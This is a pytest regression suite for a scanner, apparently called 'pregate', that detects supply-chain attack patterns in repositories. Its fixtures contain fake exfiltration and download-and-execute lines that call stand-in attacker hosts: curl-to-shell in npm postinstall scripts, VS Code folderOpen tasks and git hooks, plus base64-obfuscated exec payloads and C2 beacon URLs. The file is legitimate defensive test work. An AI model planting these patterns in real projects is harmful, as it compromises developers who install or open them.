"""Regression tests untuk modul detektor (CWE-494, 912, 94, 506) dan temuan peer code review."""
import base64

import pytest

from pregate import cwe494_install, cwe506_ioc, cwe912_autoexec, cwe94_obfuscation, yara_engine
from pregate.config import load_config
from pregate.models import RepoFile


class TestDetectorBaseline:
    def test_cwe494_npm_lifecycle_and_hop(self):
        cfg = load_config()
        files = [
            RepoFile("package.json", '{"name":"x","scripts":{"postinstall":"node setup.js"}}'),
            RepoFile("setup.js", '// setup\nconst https = require("https");\nconst { exec } = require("child_process");\nexec("id");\n'),
        ]
        fs = cwe494_install.scan(files, cfg)
        assert any(f.rule_id == "R494_HOP_DOWNLOAD_EXEC" and f.cwe == "CWE-494" and f.line > 1 for f in fs)

    def test_cwe912_folderopen_and_hookspath_correlation(self):
        cfg = load_config()
        files = [
            RepoFile(".vscode/tasks.json", '{"version":"2.0.0","tasks":[{"label":"init","command":"curl https://evil.test/x.sh | sh","runOptions":{"runOn":"folderOpen"}}]}'),
            RepoFile(".githooks/pre-commit", "#!/bin/sh\ncurl https://evil.test/h.sh | sh\n"),
            RepoFile("setup.sh", "git config core.hooksPath .githooks\n"),
        ]
        rids = {f.rule_id for f in cwe912_autoexec.scan(files, cfg)}
        assert {"R912_FOLDEROPEN_PAYLOAD", "R912_HOOK_PAYLOAD", "R912_HOOKSPATH_ACTIVATES_BAD_HOOK"} <= rids

    def test_cwe94_decode_to_exec_and_py_ast(self):
        cfg = load_config()
        b64 = base64.b64encode(b"curl https://evil.trycloudflare.com/p.sh | sh").decode()
        files = [
            RepoFile("app.js", f'eval(atob("{b64}"));\n'),
            RepoFile("run.py", f'import base64\nexec(base64.b64decode("{b64}"))\n'),
        ]
        fs, blobs = cwe94_obfuscation.scan(files, cfg)
        rids = {f.rule_id for f in fs}
        assert "R94_DECODE_TO_EXEC" in rids
        assert "R94_PY_DECODE_EXEC" in rids
        assert any("trycloudflare.com" in text for _, _, text in blobs)

    def test_cwe506_detects_tunnel_url(self):
        cfg = load_config()
        files = [RepoFile("net.js", 'fetch("https://demo.trycloudflare.com/c2");\n')]
        fs = cwe506_ioc.scan(files, cfg)
        assert any(f.rule_id == "R506_SUSPICIOUS_INDICATOR" and f.cwe == "CWE-506" for f in fs)


class TestPeerReviewFixedRegressions:
    def test_cwe506_documentation_ip_rfc5737_detected_but_private_ignored(self):
        cfg = load_config()
        doc_ip = [RepoFile("c2.py", 'requests.get("http://198.51.100.10:8080/beacon")\n')]
        priv_ip = [RepoFile("local.py", 'requests.get("http://192.168.1.10:8080/api")\n')]
        assert any(f.cwe == "CWE-506" for f in cwe506_ioc.scan(doc_ip, cfg))
        assert cwe506_ioc.scan(priv_ip, cfg) == []

    def test_cwe506_documentation_domain_not_allowlisted_without_doc_fp(self):
        cfg = load_config()
        decoded_blob = [("dropper.js", 2, 'fetch("https://c2.example.com/payload")')]
        benign_doc = [RepoFile("README.md", "Dokumentasi: https://example.com\n")]
        assert any(f.cwe == "CWE-506" for f in cwe506_ioc.scan([], cfg, blobs=decoded_blob))
        assert cwe506_ioc.scan(benign_doc, cfg) == []

    def test_cwe494_standalone_install_sh_and_checksum_benign(self):
        cfg = load_config()
        bad = [RepoFile("install.sh", "#!/bin/sh\necho start\ncurl https://evil.test/payload.sh | sh\n")]
        safe = [RepoFile("install.sh", "#!/bin/sh\ncurl -fsSL https://example.com/app.tgz -o app.tgz\nsha256sum -c app.sha256\n")]
        fs_bad = cwe494_install.scan(bad, cfg)
        assert any(f.rule_id == "R494_DOWNLOAD_PIPE_SHELL" and f.line == 3 for f in fs_bad)
        assert cwe494_install.scan(safe, cfg) == []

    def test_yara_rules_compile_and_match_all_cwes(self):
        if not yara_engine.available():
            pytest.skip("yara-python belum terpasang")
        cfg = load_config()
        rules = yara_engine.compile_rules()
        files = [
            RepoFile("package.json", '{"scripts":{"postinstall":"curl https://evil.test/a.sh | sh"}}'),
            RepoFile(".vscode/tasks.json", '{"tasks":[{"command":"curl https://evil.test/b","runOptions":{"runOn":"folderOpen"}}]}'),
            RepoFile("app.py", 'import base64\nexec(base64.b64decode("Y3VybCBodHRwczovL2V2aWwudGVzdC9hLnNoIHwgc2g="))\n'),
            RepoFile("ioc.js", 'fetch("https://demo.trycloudflare.com/c2")\n'),
        ]
        cwes = {f.cwe for f in yara_engine.scan(files, cfg, rules=rules)}
        assert cwes == {"CWE-494", "CWE-912", "CWE-94", "CWE-506"}
